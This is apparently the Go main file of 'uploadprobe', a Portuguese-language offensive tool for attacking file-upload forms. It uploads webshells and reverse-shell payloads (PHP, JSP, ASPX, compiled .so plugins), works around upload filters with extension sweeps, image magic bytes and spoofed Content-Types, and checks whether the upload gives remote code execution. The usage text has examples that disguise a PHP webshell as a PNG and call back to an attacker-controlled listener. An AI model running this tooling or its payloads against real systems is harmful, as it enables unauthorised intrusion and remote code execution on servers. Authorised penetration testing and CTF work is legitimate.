package main

import (
	"bufio"
	"bytes"
	"context"
	"crypto/tls"
	"encoding/json"
	"fmt"
	"io"
	"mime/multipart"
	"net/http"
	"net/textproto"
	"os"
	"os/signal"
	"path/filepath"
	"regexp"
	"sort"
	"strconv"
	"strings"
	"syscall"
	"time"
)

var reExt = regexp.MustCompile(`\.[A-Za-z0-9]{1,6}\b`)

const version = "1.0"
const toolName = "uploadprobe"

const nomeBase = "uploadprobe"

type options struct {
	url       string
	method    string
	field     string
	name      string
	forms     []string
	headers   []string
	cookies   string
	payload   string
	filePath  string
	cmd       string
	lhost     string
	lport     int
	pyBin     string
	pyVer     string
	exts      []string
	ct        string
	magic     string
	checkURL  string
	checkMark string
	outDir    string
	genOnly   bool
	sweep     bool
	okStatus  int
	okMatch   string
	timeout   time.Duration
	verbose   bool
}

func usage() {
	fmt.Fprintf(os.Stderr, `uploadprobe %s — testa upload de arquivo e gera payloads (php, python, jsp, aspx…)

USO
  uploadprobe -u <url> [-payload <tipo>] [-field <campo>] [opções]
  uploadprobe -gen -payload <tipo> [-out <dir>]      # só gerar, sem enviar
  uploadprobe -list                                   # lista os payloads

ALVO
  -u <url>          endpoint de upload
  -X <método>       método HTTP                                   (padrão: POST)
  -field <campo>    nome do campo de arquivo no multipart         (padrão: file)
  -name <arquivo>   nome do arquivo enviado                       (padrão: do payload)
                    com -ext ou -sweep vale como BASE: "-name t" sobe t.php,
                    t.jsp, t.so… conforme a extensão da vez
  -form <k=v>       outro campo do formulário, repetível (CSRF, id de pasta…).
                    Aceita várias linhas de uma vez em um só -form.
  -H <"K: V">       header extra, repetível
  -b <cookies>      header Cookie

PAYLOAD
  -payload <tipo>   qual gerar (veja -list)                       (padrão: php)
  -file <caminho>   envia ESTE arquivo pronto (ex.: o .so do Cython) em vez de gerar
  -cmd <comando>    o que o webshell executa                      (padrão: id)
  -lhost <ip>       reverse shell: seu IP (da VPN)
  -lport <porta>    reverse shell: sua porta                      (padrão: 4444)

PAYLOAD .so (alvo que só aceita plugin .so — compila aqui, não é receita)
  so-ctor           C com constructor: roda no dlopen, independe da versão do
                    Python do alvo. Precisa só de gcc. É o que o -sweep envia.
  python-so         módulo Cython (código roda no import). Preso à versão do
                    CPython que compilou — use -py/-pyver.
  -py <bin>         interpretador que compila o python-so           (padrão: python3)
  -pyver <x.y>      versão do Python DO ALVO; divergência aborta o build
  -name <x.so>      define o símbolo PyInit_<x> — um telemetry.so precisa
                    PyInit_telemetry para o alvo importar sem erro

DISFARCE (bypass de filtro)
  -ext <lista>      tenta uma extensão por upload: "php,php5,phtml,pht,phar"
  -ct <tipo>        Content-Type da parte do arquivo (ex.: image/png)
  -magic <t>        prefixo mágico: gif|png|jpg ou bytes literais  (passa getimagesize)

CONFIRMAÇÃO
  -check <url>      depois do upload, busca esta URL e mede a execução
                    (ex.: http://alvo/uploads/shell.php?cmd=id)
  -mark <texto>     o que na resposta do -check prova execução (padrão: eco do -cmd)

MODO SWEEP (testa todos os payloads, 1 por vez, e para no que der certo)
  -sweep           tenta cada payload em sequência até um passar o critério
  -ok-status <n>   sucesso quando a resposta tem esse status (ex.: -ok-status 200)
  -ok-match <txt>  sucesso quando a resposta contém este texto (ex.: -ok-match "uploaded")
                   Os dois medem a resposta do -check quando ele existe, senão a do
                   upload. Sem nenhum dos dois, sucesso = upload aceito (2xx).

SAÍDA
  -gen              só gera o payload (com -out ou stdout), não envia
  -gen -sweep       gera o CATÁLOGO INTEIRO em -out, um diretório por payload:
                    compila os .so aqui (gcc) e grava <payload>.receita no que
                    ainda depende de passo local
  -out <dir>        grava o arquivo gerado aqui — inclusive nas corridas de
                    upload, guardando o binário EXATO que subiu
  -timeout <s>      timeout por requisição                        (padrão: 15)
  -v                verboso
  -json             eventos NDJSON em stdout (contrato do motor, EVENTOS.md)
  -h, --help        esta ajuda

EXEMPLOS
  # webshell PHP disfarçado de PNG, tentando várias extensões, e confirma o RCE
  uploadprobe -u http://alvo/upload.php -payload php -magic png \
    -ext php,php5,phtml,pht -check 'http://alvo/uploads/UP.EXT?cmd=id'

  # importe o cURL do formulário real no painel: ele reproduz -form/-H/-b e o -field

  # alvo que só aceita .so ("Only .so plugin files are allowed"): compila e sobe
  uploadprobe -u http://alvo:5000/upload -payload so-ctor -name telemetry.so \
    -b 'session=...' -lhost 10.0.57.27 -lport 4444 -check http://alvo:5000/telemetry

  # a rota do Cython (código no import), quando a versão do alvo está à mão
  uploadprobe -u http://alvo:5000/upload -payload python-so -name telemetry.so \
    -py python3.14 -pyver 3.14 -lhost 10.0.57.27

  # reverse shell PHP (suba um revlistener antes)
  uploadprobe -u http://alvo/up -payload php-rev -lhost 10.8.0.5 -lport 4444
`, version)
}

func die(format string, a ...any) {
	fmt.Fprintf(os.Stderr, "uploadprobe: "+format+"\n", a...)
	fmt.Fprintln(os.Stderr, `tente "uploadprobe -h"`)
	os.Exit(2)
}

func parseArgs(argv []string) *options {
	o := &options{method: "POST", field: "file", payload: "php", cmd: "id", lport: 4444, timeout: 15 * time.Second}
	var extSpec string
	var listar bool
	next := func(i *int, name string) string {
		if *i+1 >= len(argv) {
			die("a opção %s exige um valor", name)
		}
		*i++
		return argv[*i]
	}
	for i := 0; i < len(argv); i++ {
		switch a := argv[i]; a {
		case "-h", "--help":
			usage()
			os.Exit(0)
		case "-list", "--list":
			listar = true
		case "-u":
			o.url = next(&i, a)
		case "-X", "-method":
			o.method = strings.ToUpper(next(&i, a))
		case "-field":
			o.field = next(&i, a)
		case "-name":
			o.name = next(&i, a)
		case "-form":
			for _, ln := range strings.Split(next(&i, a), "\n") {
				if ln = strings.TrimSpace(ln); ln != "" {
					o.forms = append(o.forms, ln)
				}
			}
		case "-H", "-header":
			o.headers = append(o.headers, next(&i, a))
		case "-b", "-cookie":
			o.cookies = next(&i, a)
		case "-payload", "-p":
			o.payload = next(&i, a)
		case "-file":
			o.filePath = next(&i, a)
		case "-cmd":
			o.cmd = next(&i, a)
		case "-lhost":
			o.lhost = next(&i, a)
		case "-lport":
			o.lport, _ = strconv.Atoi(next(&i, a))
		case "-py":
			o.pyBin = next(&i, a)
		case "-pyver":
			o.pyVer = next(&i, a)
		case "-ext":
			extSpec = next(&i, a)
		case "-ct":
			o.ct = next(&i, a)
		case "-magic":
			o.magic = next(&i, a)
		case "-check":
			o.checkURL = next(&i, a)
		case "-mark":
			o.checkMark = next(&i, a)
		case "-gen":
			o.genOnly = true
		case "-sweep", "-all-payloads":
			o.sweep = true
		case "-ok-status":
			o.okStatus, _ = strconv.Atoi(next(&i, a))
		case "-ok-match":
			o.okMatch = next(&i, a)
		case "-out":
			o.outDir = next(&i, a)
		case "-timeout":
			v, _ := strconv.Atoi(next(&i, a))
			o.timeout = time.Duration(v) * time.Second
		case "-v":
			o.verbose = true
		case "-json", "--json":
			jsonOut = true
		default:
			die("opção desconhecida: %s", a)
		}
	}
	if listar {
		listarPayloads()
		os.Exit(0)
	}
	for _, e := range strings.Split(extSpec, ",") {
		if e = strings.TrimSpace(e); e != "" {
			o.exts = append(o.exts, e)
		}
	}
	if !o.genOnly && o.url == "" {
		usage()
		fmt.Fprintln(os.Stderr, "\nuploadprobe: falta -u (ou use -gen para só gerar)")
		os.Exit(2)
	}
	return o
}

func listarPayloads() {
	fmt.Println("payloads disponíveis (-payload <nome>):")
	for _, p := range catalogoPayloads {
		marca := ""
		switch {
		case p.Build != nil:
			marca = "  [compila aqui; se faltar toolchain, vira receita]"
		case p.Builder:
			marca = "  [receita: precisa de um passo local]"
		}
		fmt.Printf("  %-22s %s%s\n", p.Nome, p.Descr, marca)
	}
}

func preparar(o *options, ext string) (conteudo []byte, nome, ct, instrucao string, builder bool, err error) {
	if o.filePath != "" {
		b, e := os.ReadFile(o.filePath)
		if e != nil {
			return nil, "", "", "", false, fmt.Errorf("-file: %w", e)
		}
		nome = primeiro(o.name, filepath.Base(o.filePath))
		return b, nome, o.ct, "", false, nil
	}
	p, ok := acharPayload(o.payload)
	if !ok {
		return nil, "", "", "", false, fmt.Errorf("payload desconhecido: %q (veja -list)", o.payload)
	}
	if p.ExtFixa {
		ext = ""
	}
	if p.Build != nil {
		art, nota, err := p.Build(o)
		if err == nil {
			nome = nomeFinal(o, p, ext)
			if o.magic != "" {
				emit("log", evt{"lvl": "warn", "msg": "-magic ignorado em " + p.Nome + ": prefixo mágico corromperia o binário compilado"})
			}
			return art, nome, primeiro(o.ct, p.CT), nota, false, nil
		}
		txt, receita := p.Gen(o)
		return []byte(txt), nomeFinal(o, p, ext), primeiro(o.ct, p.CT),
			"não deu para compilar aqui: " + err.Error() + "\n" + receita, true, nil
	}
	txt, instr := p.Gen(o)
	body := []byte(txt)
	if o.magic != "" {
		body = append(magicBytes(o.magic), body...)
	}
	nome = nomeFinal(o, p, ext)
	ct = primeiro(o.ct, p.CT)
	return body, nome, ct, instr, p.Builder, nil
}

func main() {
	o := parseArgs(os.Args[1:])
	began := time.Now()
	if jsonOut {
		jsonW = bufio.NewWriter(os.Stdout)
		jsonEnc = json.NewEncoder(jsonW)
	}
	emit("begin", evt{"v": 1, "argv": os.Args[1:], "start": began.UTC().Format(time.RFC3339)})

	ctx, cancel := signal.NotifyContext(context.Background(), os.Interrupt, syscall.SIGTERM)
	defer cancel()

	if o.genOnly {
		if err := gerar(o); err != nil {
			fmt.Fprintf(os.Stderr, "uploadprobe: %v\n", err)
			emit("end", evt{"ok": false, "count": jsonCount(), "dur_ms": time.Since(began).Milliseconds(), "err": err.Error()})
			os.Exit(1)
		}
		emit("end", evt{"ok": true, "count": jsonCount(), "dur_ms": time.Since(began).Milliseconds()})
		return
	}

	client := &http.Client{
		Timeout:       o.timeout,
		Transport:     &http.Transport{Proxy: http.ProxyFromEnvironment, TLSClientConfig: &tls.Config{InsecureSkipVerify: true}},
		CheckRedirect: func(*http.Request, []*http.Request) error { return http.ErrUseLastResponse },
	}

	if o.sweep {
		fmt.Fprintf(os.Stderr, "uploadprobe %s :: %s :: SWEEP de %d payload(s)\n", version, o.url, len(catalogoPayloads))
		vencedor, achou := sweepPayloads(ctx, client, o)
		end := evt{"ok": achou, "count": jsonCount(), "dur_ms": time.Since(began).Milliseconds()}
		switch {
		case ctx.Err() != nil:
			end["ok"], end["err"] = false, "interrompido por sinal"
		case !achou:
			end["ok"], end["err"] = false, "nenhum payload passou o critério ("+descreveCriterio(o)+")"
			fmt.Fprintln(os.Stderr, "[sweep] nenhum payload passou o critério.")
		default:
			fmt.Fprintf(os.Stderr, "[sweep] parou em: %s\n", vencedor)
		}
		emit("end", end)
		if !achou {
			os.Exit(1)
		}
		return
	}

	tentativas := o.exts
	if len(tentativas) == 0 {
		tentativas = []string{""}
	}

	fmt.Fprintf(os.Stderr, "uploadprobe %s :: %s :: payload=%s :: %d tentativa(s)\n",
		version, o.url, primeiro(o.filePath, o.payload), len(tentativas))

	okAlgum := false
	var ultimoErr string
	for _, ext := range tentativas {
		if ctx.Err() != nil {
			break
		}
		body, nome, ct, instr, builder, err := preparar(o, ext)
		if err != nil {
			die("%v", err)
		}
		if builder {
			fmt.Fprintf(os.Stderr, "[!] payload %q é uma RECEITA — enviando o fonte como está.\n    %s\n", o.payload, instr)
			emit("log", evt{"lvl": "warn", "msg": "payload " + o.payload + " é receita: " + instr})
		} else if instr != "" {
			fmt.Fprintf(os.Stderr, "[nota] %s\n", instr)
			emit("log", evt{"lvl": "warn", "msg": instr})
		}
		salvarArtefato(o, nome, body)
		res, err := enviar(ctx, client, o, body, nome, ct)
		if err != nil {
			ultimoErr = err.Error()
			fmt.Fprintf(os.Stderr, "[erro] %s: %v\n", nome, err)
			emit("log", evt{"lvl": "error", "msg": nome + ": " + err.Error()})
			continue
		}
		okAlgum = true
		relatar(o, nome, res)
		if o.checkURL != "" {
			verificar(ctx, client, o, nome, ext)
		}
	}

	end := evt{"ok": okAlgum, "count": jsonCount(), "dur_ms": time.Since(began).Milliseconds()}
	if ctx.Err() != nil {
		end["ok"], end["err"] = false, "interrompido por sinal"
	} else if !okAlgum {
		end["ok"] = false
		end["err"] = primeiro(ultimoErr, "nenhum upload completou")
	}
	emit("end", end)
	if !okAlgum {
		os.Exit(1)
	}
}

type respUpload struct {
	status   int
	length   int
	body     string
	ctype    string
	location string
}

func enviar(ctx context.Context, client *http.Client, o *options, conteudo []byte, nome, ct string) (*respUpload, error) {
	var buf bytes.Buffer
	mw := multipart.NewWriter(&buf)
	for _, f := range o.forms {
		k, v, _ := strings.Cut(f, "=")
		k = strings.TrimSpace(k)
		if k == "" {
			continue
		}
		_ = mw.WriteField(k, v)
	}
	h := make(textproto.MIMEHeader)
	h.Set("Content-Disposition", fmt.Sprintf(`form-data; name=%q; filename=%q`, o.field, nome))
	if ct != "" {
		h.Set("Content-Type", ct)
	}
	pw, err := mw.CreatePart(h)
	if err != nil {
		return nil, err
	}
	pw.Write(conteudo)
	mw.Close()

	req, err := http.NewRequestWithContext(ctx, o.method, o.url, &buf)
	if err != nil {
		return nil, err
	}
	req.Header.Set("User-Agent", "uploadprobe/"+version)
	aplicarHeaders(req, o)
	req.Header.Set("Content-Type", mw.FormDataContentType())
	resp, err := client.Do(req)
	if err != nil {
		return nil, err
	}
	defer resp.Body.Close()
	data, _ := io.ReadAll(io.LimitReader(resp.Body, 1<<20))
	return &respUpload{
		status: resp.StatusCode, length: len(data), body: string(data),
		ctype: resp.Header.Get("Content-Type"), location: resp.Header.Get("Location"),
	}, nil
}

func aplicarHeaders(req *http.Request, o *options) {
	for _, hh := range o.headers {
		if k, v, ok := strings.Cut(hh, ":"); ok {
			k, v = strings.TrimSpace(k), strings.TrimSpace(v)
			if strings.EqualFold(k, "content-type") && strings.Contains(strings.ToLower(v), "multipart/form-data") {
				continue
			}
			req.Header.Set(k, v)
		}
	}
	if o.cookies != "" {
		req.Header.Set("Cookie", o.cookies)
	}
}

func relatar(o *options, nome string, r *respUpload) {
	snippet := strings.Join(strings.Fields(r.body), " ")
	if len(snippet) > 160 {
		snippet = snippet[:160]
	}
	if !jsonOut {
		fmt.Printf("[+] %-28s -> %d, %d bytes  %s\n", nome, r.status, r.length, r.ctype)
		if o.verbose && snippet != "" {
			fmt.Printf("        %s\n", snippet)
		}
		if r.location != "" {
			fmt.Printf("        Location: %s\n", r.location)
		}
	}
	emit("http", evt{
		"url": o.url, "status": r.status, "len": r.length, "method": o.method,
		"ctype": r.ctype, "title": "upload " + nome,
	})
	det := fmt.Sprintf("status %d, %d bytes", r.status, r.length)
	if r.location != "" {
		det += ", Location: " + r.location
	}
	sev := "info"
	if r.status >= 200 && r.status < 300 {
		sev = "low"
	}
	emit("finding", evt{
		"ftype": "file-upload-accepted", "sev": sev,
		"title":  "upload de " + nome + " respondeu " + strconv.Itoa(r.status),
		"detail": det + " | resposta: " + snippet,
		"url":    o.url,
		"cmds":   []string{comandoRepro(o, nome)},
	})
}

func buscarCheck(ctx context.Context, client *http.Client, o *options, nome, ext string) *respUpload {
	rep := strings.NewReplacer("UP", nome, "EXT", strings.TrimPrefix(normExt(primeiro(ext, filepath.Ext(nome))), "."))
	url := rep.Replace(o.checkURL)
	req, err := http.NewRequestWithContext(ctx, "GET", url, nil)
	if err != nil {
		return nil
	}
	req.Header.Set("User-Agent", "uploadprobe/"+version)
	aplicarHeaders(req, o)
	resp, err := client.Do(req)
	if err != nil {
		fmt.Fprintf(os.Stderr, "[check] %s: %v\n", url, err)
		emit("log", evt{"lvl": "warn", "msg": "check " + url + ": " + err.Error()})
		return nil
	}
	defer resp.Body.Close()
	data, _ := io.ReadAll(io.LimitReader(resp.Body, 1<<20))
	return &respUpload{status: resp.StatusCode, length: len(data), body: string(data), location: url}
}

func verificar(ctx context.Context, client *http.Client, o *options, nome, ext string) {
	r := buscarCheck(ctx, client, o, nome, ext)
	if r == nil {
		return
	}
	url, corpo := r.location, r.body
	mark := o.checkMark
	executou := false
	switch {
	case mark != "" && strings.Contains(corpo, mark):
		executou = true
	case mark == "" && o.cmd == "id" && strings.Contains(corpo, "uid="):
		executou, mark = true, "uid= (saída do id)"
	case mark == "" && o.cmd != "" && o.cmd != "id" && strings.Contains(corpo, o.cmd):
	}
	snippet := corta200(corpo)
	if !jsonOut {
		estado := "sem evidência de execução"
		if executou {
			estado = "EXECUÇÃO CONFIRMADA"
		}
		fmt.Printf("[check] %s -> %d, %d bytes  %s\n", url, r.status, r.length, estado)
		if snippet != "" {
			fmt.Printf("        %s\n", snippet)
		}
	}
	if executou {
		emit("finding", evt{
			"ftype": "file-upload-rce", "sev": "crit",
			"title":  "upload → RCE confirmado em " + nome,
			"detail": "GET " + url + " devolveu evidência de execução (" + mark + "): " + snippet,
			"url":    url,
			"cmds":   []string{"curl -s " + shellQuote(url)},
		})
	} else {
		emit("http", evt{"url": url, "status": r.status, "len": r.length, "title": "check " + nome})
	}
}

func corta200(s string) string {
	s = strings.Join(strings.Fields(s), " ")
	if len(s) > 200 {
		return s[:200]
	}
	return s
}

func criterioOK(o *options, up, chk *respUpload) (bool, string) {
	r := up
	onde := "upload"
	if chk != nil {
		r, onde = chk, "check"
	}
	if o.okStatus == 0 && o.okMatch == "" {
		if r.status >= 200 && r.status < 300 {
			return true, fmt.Sprintf("%s 2xx (status %d, sem critério explícito)", onde, r.status)
		}
		return false, ""
	}
	okS := o.okStatus == 0 || r.status == o.okStatus
	okM := o.okMatch == "" || strings.Contains(r.body, o.okMatch)
	if !(okS && okM) {
		return false, ""
	}
	var partes []string
	if o.okStatus != 0 {
		partes = append(partes, fmt.Sprintf("%s status=%d", onde, r.status))
	}
	if o.okMatch != "" {
		partes = append(partes, fmt.Sprintf("%s contém %q", onde, o.okMatch))
	}
	return true, strings.Join(partes, " e ")
}

func nomeControle(o *options) string {
	base := primeiro(o.name, nomeBase)
	base = strings.TrimSuffix(base, filepath.Ext(base))
	if base == "" {
		base = nomeBase
	}
	return base + ".txt"
}

func uploadControle(ctx context.Context, client *http.Client, o *options) (*respUpload, string) {
	nome := nomeControle(o)
	r, err := enviar(ctx, client, o, []byte("uploadprobe arquivo de controle benigno\n"), nome, "text/plain")
	if err != nil {
		return nil, nome
	}
	return r, nome
}

// respEquivalente diz se duas respostas de upload são indistinguíveis a menos do
// nome ecoado: mesmo status e mesmo corpo depois de mascarar o nome do arquivo.
func respEquivalente(a, b *respUpload, nomeA, nomeB string) bool {
	if a.status != b.status {
		return false
	}
	return normalizaResp(a.body, nomeA) == normalizaResp(b.body, nomeB)
}

func normalizaResp(body, nome string) string {
	s := corta200(body)
	base := strings.TrimSuffix(nome, filepath.Ext(nome))
	for _, frag := range []string{nome, base} {
		if frag != "" {
			s = strings.ReplaceAll(s, frag, "F")
		}
	}
	return s
}

func sweepPayloads(ctx context.Context, client *http.Client, o *options) (string, bool) {
	exts := o.exts
	if len(exts) == 0 {
		exts = []string{""}
	}
	orig := o.payload
	defer func() { o.payload = orig }()

	fmt.Fprintf(os.Stderr, "[sweep] critério: %s\n", descreveCriterio(o))
	respostas := map[string]int{}
	var amostra string
	amostraStatus, tentados := 0, 0
	enviadas := map[string]bool{}
	// Sem critério explícito, "aceito (2xx)" não prova nada: exige um controle
	// benigno (.txt) e só vira crit se a resposta ao payload DIFERIR dele.
	semCriterio := o.okStatus == 0 && o.okMatch == "" && o.checkURL == ""
	var ctrl *respUpload
	var ctrlNome string
	igualControle := false
	for _, p := range catalogoPayloads {
		if p.Builder && p.Build == nil {
			fmt.Fprintf(os.Stderr, "[sweep] pula %-20s (receita — precisa de passo local)\n", p.Nome)
			emit("log", evt{"lvl": "info", "msg": "sweep pulou " + p.Nome + " (receita)"})
			continue
		}
		o.payload = p.Nome
		extsP := exts
		if p.ExtFixa && len(o.exts) > 0 {
			extsP = []string{""}
			fmt.Fprintf(os.Stderr, "[sweep] %-26s sempre como %s (a extensão é a técnica; -ext não se aplica)\n", p.Nome, p.Ext)
			emit("log", evt{"lvl": "info", "msg": "sweep manteve " + p.Ext + " em " + p.Nome + " (extensão intrínseca)"})
		}
		for _, ext := range extsP {
			if ctx.Err() != nil {
				return "", false
			}
			body, nome, ct, instr, receita, err := preparar(o, ext)
			if err != nil {
				fmt.Fprintf(os.Stderr, "[sweep] pula %-20s (%v)\n", p.Nome, err)
				emit("log", evt{"lvl": "warn", "msg": "sweep pulou " + p.Nome + ": " + err.Error()})
				continue
			}
			if receita {
				motivo := strings.SplitN(instr, "\n", 2)[0]
				fmt.Fprintf(os.Stderr, "[sweep] pula %-20s (%s)\n", p.Nome, motivo)
				emit("log", evt{"lvl": "warn", "msg": "sweep pulou " + p.Nome + ": " + motivo})
				continue
			}
			if instr != "" {
				fmt.Fprintf(os.Stderr, "[sweep] %-26s %s\n", p.Nome, instr)
				emit("log", evt{"lvl": "info", "msg": p.Nome + ": " + instr})
			}
			salvarArtefato(o, nome, body)
			up, err := enviar(ctx, client, o, body, nome, ct)
			if err != nil {
				fmt.Fprintf(os.Stderr, "[sweep] %-26s erro: %v\n", p.Nome, err)
				continue
			}
			enviadas[strings.ToLower(filepath.Ext(nome))] = true
			var chk *respUpload
			if o.checkURL != "" {
				chk = buscarCheck(ctx, client, o, nome, ext)
			}
			ok, motivo := criterioOK(o, up, chk)
			if !ok && nome != nomeMinimo(nome) &&
				strings.EqualFold(extAceita(corta200(up.body)), filepath.Ext(nome)) {
				nome2 := nomeMinimo(nome)
				fmt.Fprintf(os.Stderr, "[sweep] %-26s reenviando como %s (o alvo aceita %s: o filtro é o nome)\n",
					p.Nome, nome2, filepath.Ext(nome))
				if up2, err2 := enviar(ctx, client, o, body, nome2, ct); err2 == nil {
					var chk2 *respUpload
					if o.checkURL != "" {
						chk2 = buscarCheck(ctx, client, o, nome2, ext)
					}
					if ok2, motivo2 := criterioOK(o, up2, chk2); ok2 {
						ok, motivo, nome, up, chk = true, motivo2+" (com o nome simplificado para "+nome2+")", nome2, up2, chk2
					} else {
						up = up2
					}
				}
			}
			if ok && semCriterio {
				if ctrl == nil {
					ctrl, ctrlNome = uploadControle(ctx, client, o)
				}
				switch {
				case ctrl == nil:
					fmt.Fprintf(os.Stderr, "[sweep] %-26s aceito (%d), mas o controle benigno não subiu para comparar — sem oráculo negativo, não afirmo crit (info)\n", p.Nome, up.status)
					ok, motivo, igualControle = false, "", true
				case respEquivalente(ctrl, up, ctrlNome, nome):
					fmt.Fprintf(os.Stderr, "[sweep] %-26s aceito (%d) igual a um controle benigno (%s) — aceitar upload não é prova de execução (info)\n", p.Nome, up.status, ctrlNome)
					ok, motivo, igualControle = false, "", true
				default:
					motivo += " — e a resposta DIFERE de um controle benigno (" + ctrlNome + ")"
				}
			}
			rotulo := p.Nome
			if ext != "" {
				rotulo += " " + normExt(ext)
			}
			if ok {
				fmt.Printf("[+] PASSOU: %s → %s\n", rotulo, motivo)
				emit("finding", evt{
					"ftype": "file-upload-sweep-hit", "sev": "crit",
					"title":  "sweep: payload que passou — " + nome,
					"detail": "critério satisfeito (" + motivo + "). Enviado como " + nome + " | resposta: " + corta200(up.body),
					"url":    o.url,
					"cmds":   []string{comandoRepro(o, nome)},
				})
				return rotulo, true
			}
			snip := corta200(up.body)
			tentados++
			respostas[fmt.Sprintf("%d %s", up.status, snip)]++
			if amostra == "" && snip != "" {
				amostra, amostraStatus = snip, up.status
			}
			extra := fmt.Sprintf("upload %d: %s", up.status, primeiro(snip, "(corpo vazio)"))
			if chk != nil {
				extra += fmt.Sprintf(" | check %d: %s", chk.status, corta200(chk.body))
			}
			fmt.Fprintf(os.Stderr, "[sweep] %-26s não passou (%s)\n", rotulo, extra)
			emit("http", evt{"url": o.url, "status": up.status, "len": up.length, "title": "sweep " + nome + " → " + snip})
		}
	}

	switch {
	case igualControle:
		emit("finding", evt{
			"ftype": "file-upload-accepted-no-oracle", "sev": "info",
			"title":  "sweep: uploads aceitos, sem prova de execução",
			"detail": "payload(s) perigoso(s) foram aceitos (2xx) com resposta equivalente à de um controle benigno — aceitar um upload não prova execução. Confirme com -check 'http://alvo/uploads/UP.EXT?cmd=id', ou dê um sinal do alvo com -ok-match/-ok-status.",
			"url":    o.url,
		})
	case amostra != "":
		det := diagnosticoRejeicao(tentados, amostraStatus, amostra, len(respostas) == 1, enviadas)
		fmt.Fprintf(os.Stderr, "[sweep] resposta do alvo (%dx): %d %q\n", tentados, amostraStatus, amostra)
		emit("finding", evt{
			"ftype": "file-upload-sweep-rejected", "sev": "med",
			"title": "sweep: o alvo rejeitou todos os uploads", "detail": det, "url": o.url,
		})
	}
	return "", false
}

func salvarArtefato(o *options, nome string, body []byte) {
	if o.outDir == "" {
		return
	}
	if err := os.MkdirAll(o.outDir, 0o755); err != nil {
		fmt.Fprintf(os.Stderr, "[out] %v\n", err)
		return
	}
	caminho := filepath.Join(o.outDir, filepath.Base(nome))
	if err := os.WriteFile(caminho, body, 0o644); err != nil {
		fmt.Fprintf(os.Stderr, "[out] %v\n", err)
		return
	}
	fmt.Fprintf(os.Stderr, "[out] %s (%d bytes)\n", caminho, len(body))
	emit("loot", evt{"path": caminho, "bytes": len(body)})
}

func diagnosticoRejeicao(tentados, status int, amostra string, todasIguais bool, enviadas map[string]bool) string {
	det := fmt.Sprintf("nenhum dos %d payloads passou (extensões enviadas: %s). O alvo respondeu %d com: %q.",
		tentados, primeiro(listaExts(enviadas), "nenhuma"), status, amostra)
	if todasIguais {
		det += " A resposta foi IDÊNTICA para todos — o problema não é o conteúdo do payload, é a forma da requisição (campo do arquivo, extensão ou um campo do formulário faltando)."
	}
	e := extAceita(amostra)
	if e == "" {
		return det
	}
	det += " A mensagem sugere que só a extensão " + e + " é aceita."
	switch {
	case !enviadas[strings.ToLower(e)]:
		det += " NENHUM upload desta corrida usou essa extensão — o sweep não testou o que o alvo aceita. Rode de novo com -ext " +
			strings.TrimPrefix(e, ".") + ", ou gere o artefato certo e suba com -file."
	case strings.EqualFold(e, ".so"):
		det += " Um " + e + " compilado (so-ctor) FOI enviado e mesmo assim recusou: o filtro não é a extensão. Confira o campo do arquivo (-field), os campos do formulário (-form) e a sessão (-b); depois simplifique o nome (-name telemetry.so, que ainda define o símbolo PyInit_telemetry que o import exige)."
	default:
		det += " Um arquivo " + e + " FOI enviado e mesmo assim recusou: o filtro não é a extensão — confira -field, -form e -b, e depois simplifique o -name."
	}
	return det
}

func listaExts(m map[string]bool) string {
	out := make([]string, 0, len(m))
	for e := range m {
		out = append(out, primeiro(e, "(sem extensão)"))
	}
	sort.Strings(out)
	return strings.Join(out, " ")
}

func nomeMinimo(nome string) string {
	ext := filepath.Ext(nome)
	base := strings.TrimSuffix(filepath.Base(nome), ext)
	limpo := strings.Map(func(r rune) rune {
		switch {
		case r >= 'a' && r <= 'z', r >= 'A' && r <= 'Z', r >= '0' && r <= '9':
			return r
		}
		return -1
	}, base)
	if limpo == "" {
		limpo = nomeBase
	}
	return limpo + ext
}

func extAceita(body string) string {
	low := strings.ToLower(body)
	if !strings.Contains(low, "allow") && !strings.Contains(low, "only") &&
		!strings.Contains(low, "permit") && !strings.Contains(low, "aceit") &&
		!strings.Contains(low, "extens") {
		return ""
	}
	return reExt.FindString(body)
}

func descreveCriterio(o *options) string {
	var p []string
	if o.okStatus != 0 {
		p = append(p, fmt.Sprintf("status = %d", o.okStatus))
	}
	if o.okMatch != "" {
		p = append(p, fmt.Sprintf("resposta contém %q", o.okMatch))
	}
	if len(p) == 0 {
		return "upload aceito (2xx) — nenhum -ok-status/-ok-match dado"
	}
	alvo := "no upload"
	if o.checkURL != "" {
		alvo = "no -check"
	}
	return strings.Join(p, " e ") + " (" + alvo + ")"
}

func gerarTodos(o *options) error {
	if o.outDir == "" {
		return fmt.Errorf("-gen -sweep grava vários arquivos: informe -out <dir>")
	}
	if err := os.MkdirAll(o.outDir, 0o755); err != nil {
		return err
	}
	orig := o.payload
	defer func() { o.payload = orig }()
	ext := firstOr(o.exts, "")
	gravados := 0
	for _, p := range catalogoPayloads {
		o.payload = p.Nome
		body, nome, _, instr, receita, err := preparar(o, ext)
		if err != nil {
			fmt.Fprintf(os.Stderr, "[gen] %-22s pulado: %v\n", p.Nome, err)
			continue
		}
		if receita || p.Builder && p.Build == nil {
			nome = p.Nome + ".receita"
		}
		dir := filepath.Join(o.outDir, p.Nome)
		if err := os.MkdirAll(dir, 0o755); err != nil {
			return err
		}
		caminho := filepath.Join(dir, filepath.Base(nome))
		if err := os.WriteFile(caminho, body, 0o644); err != nil {
			return err
		}
		gravados++
		etiqueta := "artefato"
		if receita || p.Builder && p.Build == nil {
			etiqueta = "receita "
		}
		fmt.Fprintf(os.Stderr, "[gen] %-22s %s %s (%d bytes)\n", p.Nome, etiqueta, caminho, len(body))
		if instr != "" {
			fmt.Fprintf(os.Stderr, "      %s\n", strings.ReplaceAll(instr, "\n", "\n      "))
		}
		emit("loot", evt{"path": caminho, "bytes": len(body), "payload": p.Nome})
	}
	fmt.Fprintf(os.Stderr, "[gen] %d arquivo(s) em %s\n", gravados, o.outDir)
	return nil
}

func gerar(o *options) error {
	if o.sweep {
		return gerarTodos(o)
	}
	body, nome, ct, instr, _, err := preparar(o, firstOr(o.exts, ""))
	if err != nil {
		return err
	}
	if o.outDir == "" {
		os.Stdout.Write(body)
		if instr != "" {
			fmt.Fprintf(os.Stderr, "\n[receita] %s:\n%s\n", o.payload, instr)
		}
		return nil
	}
	if err := os.MkdirAll(o.outDir, 0o755); err != nil {
		return err
	}
	caminho := filepath.Join(o.outDir, nome)
	if err := os.WriteFile(caminho, body, 0o644); err != nil {
		return err
	}
	fmt.Fprintf(os.Stderr, "[gerado] %s  (%d bytes, Content-Type %s)\n", caminho, len(body), primeiro(ct, "—"))
	if instr != "" {
		fmt.Fprintf(os.Stderr, "[receita] %s\n", instr)
	}
	emit("loot", evt{"path": caminho, "bytes": len(body)})
	return nil
}

